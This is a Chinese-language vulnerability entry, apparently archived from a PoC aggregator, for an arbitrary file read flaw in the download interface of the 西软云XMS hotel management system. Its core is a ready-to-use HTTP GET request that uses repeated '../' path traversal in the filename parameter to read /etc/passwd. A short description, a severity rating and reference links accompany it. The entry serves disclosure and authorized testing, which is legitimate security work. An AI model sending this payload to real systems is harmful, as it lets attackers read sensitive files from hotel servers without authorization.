---
title: 西软云XMS download 存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: 西软云XMS
published: '2025-11-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10328.html
biupoc_url: https://poc.biu.life/ti/JPSZvSE7w_bxlYJpFMYiZ0o6w4HiIJtJ-rcdY2-ReJ9UDdyD84kNxv6olG5l411JapRLD_8lLE6gA8tsxMBtHJb1TRE63RBu89JPmJ3TTQ
references:
- https://cn-sec.com/archives/tag/%E8%A5%BF%E8%BD%AF%E4%BA%91xms
- https://www.yingjikeji.cn/sys-nd/690.html
- https://www.ddpoc.com/DVB-2025-10328.html
- https://github.com/zan8in/wy876-POC
- https://www.ddpoc.com/DVB-2024-6309.html
---

# 西软云XMS download 存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JPSZvSE7w_bxlYJpFMYiZ0o6w4HiIJtJ-rcdY2-ReJ9UDdyD84kNxv6olG5l411JapRLD_8lLE6gA8tsxMBtHJb1TRE63RBu89JPmJ3TTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：西软云XMS
- **收录日期**：2025-11-11
- **PoC 状态**：Public

## 描述

西软云 XMS 是基于云平台数据中心开发的支持多酒店、多语言、多平台的酒店管理系统。西软云XMS download接口存在任意文件读取漏洞。未经授权的远程攻击者可以利用该漏洞，造成敏感信息泄露。

## PoC

```http
GET /FoxhisFileServer/action?method=download&filename=/..//..//..//..//..//..//..//..//..//..//..//../etc/passwd HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Safari/537.36
```

独立文件：[`pocs/2025/2025_西软云xms-download-存在任意文件读取漏洞.http`](../../pocs/2025/2025_西软云xms-download-存在任意文件读取漏洞.http)


## 参考链接

- https://cn-sec.com/archives/tag/%E8%A5%BF%E8%BD%AF%E4%BA%91xms
- https://www.yingjikeji.cn/sys-nd/690.html
- https://www.ddpoc.com/DVB-2025-10328.html
- https://github.com/zan8in/wy876-POC
- https://www.ddpoc.com/DVB-2024-6309.html
